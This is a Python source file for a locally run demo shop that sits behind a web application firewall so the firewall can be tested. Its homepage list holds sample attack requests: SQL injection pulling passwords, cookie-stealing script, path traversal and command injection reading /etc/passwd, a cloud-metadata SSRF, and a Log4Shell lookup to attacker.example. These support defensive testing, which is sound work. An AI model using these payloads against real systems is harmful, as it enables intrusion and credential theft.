"""Halden Outfitters: a small demo shop that sits *behind* the Cairnwall WAF.

It is deliberately NOT vulnerable (inputs are validated and HTML-escaped) - it exists so the WAF
has a real application to protect, and so attack requests have somewhere to go. Run on 127.0.0.1:9100.
"""

import html
import json
import os
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlsplit

PRODUCTS = [
    {"id": 1, "name": "Trail runner shoes", "price": 89.0}, {"id": 2, "name": "Waterproof jacket", "price": 149.0},
    {"id": 3, "name": "Wool hiking socks", "price": 14.5}, {"id": 4, "name": "40 L backpack", "price": 119.0},
    {"id": 5, "name": "Insulated bottle", "price": 24.0}, {"id": 6, "name": "Headlamp", "price": 32.0},
]

CSS = ("body{font-family:system-ui,sans-serif;max-width:860px;margin:0 auto;padding:24px;color:#161a21}"
       "a{color:#1f7a6d}header{display:flex;justify-content:space-between;align-items:center;border-bottom:1px solid #dde1e7;padding-bottom:12px}"
       ".note{background:#fff7e0;border:1px solid #f3d98a;border-radius:8px;padding:10px 14px;font-size:14px}"
       "code{background:#f1f3f6;padding:1px 5px;border-radius:4px}li{margin:4px 0}input,textarea{font:inherit;padding:6px;width:100%;max-width:420px}"
       "table{border-collapse:collapse}td,th{border-bottom:1px solid #eee;padding:6px 10px;text-align:left}")

TRY = [
    ("SQL injection", "/search?q=' OR 1=1--"), ("SQL injection (UNION)", "/product?id=1 UNION SELECT username,password FROM users"),
    ("Cross-site scripting", "/search?q=<script>alert(document.cookie)</script>"), ("Path traversal", "/download?file=../../../../etc/passwd"),
    ("Command injection", "/tools/ping?host=127.0.0.1;cat /etc/passwd"), ("SSRF (cloud metadata)", "/fetch?url=http://169.254.169.254/latest/meta-data/"),
    ("Log4Shell", "/search?q=${jndi:ldap://attacker.example/a}"), ("Template injection", "/greet?name={{7*7}}"),
    ("Normal search", "/search?q=winter boots"), ("Normal product", "/product?id=2"),
]


def page(title, body):
    return (f"<!doctype html><html><head><meta charset='utf-8'><meta name='viewport' content='width=device-width,initial-scale=1'>"
            f"<title>{html.escape(title)} · Halden Outfitters</title><style>{CSS}</style></head><body>"
            f"<header><b><a href='/' style='color:inherit;text-decoration:none'>Halden Outfitters</a></b>"
            f"<nav><a href='/search?q=boots'>Search</a> · <a href='/login'>Sign in</a> · <a href='/contact'>Contact</a></nav></header>{body}"
            f"<p style='margin-top:40px;font-size:12px;color:#777'>Demo application protected by Cairnwall WAF. It is not intentionally vulnerable.</p></body></html>").encode()


class App(BaseHTTPRequestHandler):
    server_version = "HaldenShop"
    sys_version = ""

    def log_message(self, *a):
        pass

    def send(self, status, body, ctype="text/html; charset=utf-8"):
        self.send_response(status)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Content-Security-Policy", "default-src 'self'; style-src 'unsafe-inline'")
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        sp = urlsplit(self.path)
        q = {k: v[0] for k, v in parse_qs(sp.query).items()}
        p = sp.path
        if p == "/":
            items = "".join(f"<li><a href='/product?id={x['id']}'>{html.escape(x['name'])}</a>: ${x['price']:.2f}</li>" for x in PRODUCTS)
            tries = "".join(f"<li>{html.escape(n)}: <a href='{html.escape(u, quote=True)}'><code>{html.escape(u)}</code></a></li>" for n, u in TRY)
            return self.send(200, page("Shop", f"<h1>Gear for the long way round</h1><ul>{items}</ul>"
                                               f"<div class='note'><b>Try the WAF.</b> These links send real attack payloads. Cairnwall should block "
                                               f"the attacks and let the normal requests through:<ul>{tries}</ul></div>"))
        if p == "/search":
            term = q.get("q", "")
            hits = [x for x in PRODUCTS if term.lower() in x["name"].lower()]
            rows = "".join(f"<li>{html.escape(x['name'])}</li>" for x in hits) or "<li>No products found.</li>"
            return self.send(200, page("Search", f"<h1>Results for “{html.escape(term)}”</h1><ul>{rows}</ul>"))
        if p == "/product":
            try:
                pid = int(q.get("id", ""))
                x = next(x for x in PRODUCTS if x["id"] == pid)
            except (ValueError, StopIteration):
                return self.send(404, page("Not found", "<h1>Product not found</h1>"))
            return self.send(200, page(x["name"], f"<h1>{html.escape(x['name'])}</h1><p>${x['price']:.2f}</p>"))
        if p == "/api/products":
            return self.send(200, json.dumps(PRODUCTS).encode(), "application/json")
        if p == "/login":
            return self.send(200, page("Sign in", "<h1>Sign in</h1><form method='post'><p><input name='username' placeholder='Username'></p>"
                                                  "<p><input name='password' type='password' placeholder='Password'></p><button>Sign in</button></form>"))
        if p == "/contact":
            return self.send(200, page("Contact", "<h1>Contact us</h1><form method='post'><p><input name='name' placeholder='Name'></p>"
                                                  "<p><input name='email' placeholder='Email'></p><p><textarea name='message' rows='4' placeholder='Message'></textarea></p><button>Send</button></form>"))
        if p in ("/download", "/fetch", "/tools/ping", "/greet"):
            return self.send(200, page("Unavailable", "<h1>This feature is disabled in the demo</h1><p>The request reached the application, so the WAF allowed it.</p>"))
        if p in ("/favicon.ico", "/robots.txt"):
            return self.send(200, b"User-agent: *\nDisallow:\n" if p == "/robots.txt" else b"", "text/plain")
        return self.send(404, page("Not found", "<h1>Page not found</h1>"))

    def do_POST(self):
        n = min(int(self.headers.get("Content-Length") or 0), 100_000)
        raw = self.rfile.read(n).decode("utf-8", "replace")
        p = urlsplit(self.path).path
        if p == "/login":
            return self.send(401, page("Sign in", "<h1>Sign in failed</h1><p>Demo accounts are not enabled.</p>"))
        if p == "/contact":
            return self.send(200, page("Thanks", "<h1>Thanks, we'll be in touch.</h1>"))
        if p.startswith("/api/"):
            try:
                data = json.loads(raw or "{}")
            except ValueError:
                return self.send(400, b'{"error":"invalid json"}', "application/json")
            return self.send(201, json.dumps({"ok": True, "received_fields": sorted(data)[:20] if isinstance(data, dict) else []}).encode(), "application/json")
        return self.send(404, page("Not found", "<h1>Page not found</h1>"))

    do_PUT = do_POST


def main():
    port = int(os.environ.get("DEMO_APP_PORT", "9100"))
    ThreadingHTTPServer.request_queue_size = 256
    srv = ThreadingHTTPServer(("127.0.0.1", port), App)
    srv.daemon_threads = True
    print(f"[demo-app] Halden Outfitters on http://127.0.0.1:{port}", flush=True)
    srv.serve_forever()


if __name__ == "__main__":
    main()
